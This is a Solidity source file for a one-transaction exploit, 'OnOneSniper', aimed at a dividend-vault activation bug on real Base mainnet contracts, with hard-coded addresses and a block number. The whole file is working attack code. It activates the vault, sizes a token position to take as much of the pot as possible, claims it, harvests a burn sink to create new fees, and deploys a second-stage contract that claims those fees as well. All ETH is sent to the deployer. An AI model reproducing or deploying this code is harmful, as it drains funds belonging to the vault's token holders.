// SPDX-License-Identifier: MIT
pragma solidity 0.8.26;

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}
interface IDividendVaultLike {
    function activate() external;
    function claim() external;
    function circulating() external view returns (uint256);
    function accPerShare() external view returns (uint256);
}
interface ILaunchRouterLike {
    function buy(address, uint256, uint256, address, uint256) external payable returns (uint256);
    function sell(address, uint256, uint256, address, uint256) external returns (uint256);
}
interface IFeeEscrowLike {
    function credited(address, address) external view returns (uint256);
}
interface ICoinBurnSinkLike {
    function harvest(uint256) external returns (uint256);
}

/// @notice Shared exploit logic for the OnOne legacy DividendVault zero-balance pre-activation bug.
/// Deployed bytecode targets Base mainnet (chain id 8453) block 77072284 state:
///  - SPIKE vault 0x7301... has escrow-credited 0.005049687570557984 ETH, accPerShare=0, circ=3087778771858359165212
///  - SPIKE CoinBurnSink 0x6Add... has 0.005049687570558 ETH, harvest(0) buys SPIKE into DEAD,
///    which generates fresh fees for a second vault claim from a fresh address (Stage2).
abstract contract SniperBase {
    address internal constant VAULT  = 0x7301AA3ED915BEBd446048bB775DeBE09aEE2f3B;
    address internal constant TOKEN  = 0xB2000000000000000000009D0bC8193dFF54b4F1;
    address internal constant ROUTER = 0xA20e3737227c6c707B1CF5Bec879723c984470Ee;
    address internal constant ESCROW = 0xA254AA83FE36c35dBeE3B2f23b01d80128185b49;
    address internal constant SINK   = 0x6AddacB7BFb9c3d6bA8212ba48a145BA448cC373;
    address internal constant DEAD   = 0x000000000000000000000000000000000000dEaD;
    uint256 internal constant SEED  = 4_900_000_000_000; // 0.0000049 ETH: buys >= current circulating SPIKE

    event StageExecuted(
        uint256 indexed stage, uint256 potBefore, uint256 buyFee, uint256 keptTokens, uint256 payoutAfter
    );

    function _runSniper(uint256 stage) internal {
        uint256 seed = msg.value;
        require(seed == SEED, "seed");
        uint256 C = IDividendVaultLike(VAULT).circulating();
        IDividendVaultLike(VAULT).activate();
        uint256 P = VAULT.balance;
        uint256 aps1 = IDividendVaultLike(VAULT).accPerShare();
        ILaunchRouterLike(ROUTER).buy{value: seed}(TOKEN, seed, 0, address(0), block.timestamp);
        uint256 B = IERC20Like(TOKEN).balanceOf(address(this));
        uint256 F = IFeeEscrowLike(ESCROW).credited(VAULT, address(0));
        uint256 K = _optK(C, aps1, F, B, P + F);
        if (B > K) IERC20Like(TOKEN).transfer(DEAD, B - K);
        IDividendVaultLike(VAULT).claim();
        // Permissionless sink harvest is optional: each buy of the sink's 0.005049... ETH creates
        // fresh vault fees that Stage2 claims; ignore failure if someone already harvested it.
        if (IFeeEscrowLike(ESCROW).credited(SINK, address(0)) > 0) {
            (bool okSink,) = SINK.call(abi.encodeWithSelector(ICoinBurnSinkLike.harvest.selector, uint256(0)));
            okSink; // result intentionally ignored; exploit does not depend on it
        }
        IERC20Like(TOKEN).approve(ROUTER, type(uint256).max);
        ILaunchRouterLike(ROUTER).sell(TOKEN, IERC20Like(TOKEN).balanceOf(address(this)), 0, address(0), block.timestamp);
        emit StageExecuted(stage, P, F, K, address(this).balance);
    }

    /// @dev Largest K <= B such that pending(K) after the claim's optional second harvest does not
    /// exceed the vault's available balance P + F. K*(aps1 + F*1e18/(C+K))/1e18 <= P + F.
    function _optK(uint256 C, uint256 aps1, uint256 F, uint256 B, uint256 total)
        internal
        pure
        returns (uint256)
    {
        uint256 lo = 0;
        uint256 hi = B;
        while (lo < hi) {
            uint256 mid = (lo + hi + 1) / 2;
            uint256 aps2 = aps1 + (F * 1e18) / (C + mid);
            uint256 pend = (mid * aps2) / 1e18;
            if (pend <= total) lo = mid;
            else hi = mid - 1;
        }
        return lo;
    }

    receive() external payable {}
}

/// @notice One-transaction exploit: claims the full pre-existing pot, harvests the sink to generate
/// fresh fees, sells the retained SPIKE, then optionally deploys a second fresh-address stage to
/// claim the newly generated vault fees. Sends all ETH to the transaction sender (msg.sender).
contract OnOneSniper is SniperBase {
    uint256 internal constant MIN_STAGE2_POT = 20_000_000_000_000; // 0.00002 ETH profitability floor

    constructor() payable {
        require(msg.value == SEED, "seed");
        _runSniper(1);
        if (IFeeEscrowLike(ESCROW).credited(VAULT, address(0)) >= MIN_STAGE2_POT) {
            new OnOneSniperStage2{value: SEED}();
        }
        uint256 total = address(this).balance;
        uint256 profit = total - msg.value;
        emit StageExecuted(0, total, 0, 0, profit);
        (bool ok,) = msg.sender.call{value: total}("");
        require(ok, "send");
    }
}

/// @notice Fresh address (never activated) claims fees generated by OnOneSniper's sink harvest and
/// sell; returns all ETH to its deployer (OnOneSniper) which forwards to the EOA.
contract OnOneSniperStage2 is SniperBase {
    constructor() payable {
        require(msg.value == SEED, "seed");
        _runSniper(2);
        uint256 total = address(this).balance;
        (bool ok,) = msg.sender.call{value: total}("");
        require(ok, "send");
    }
}
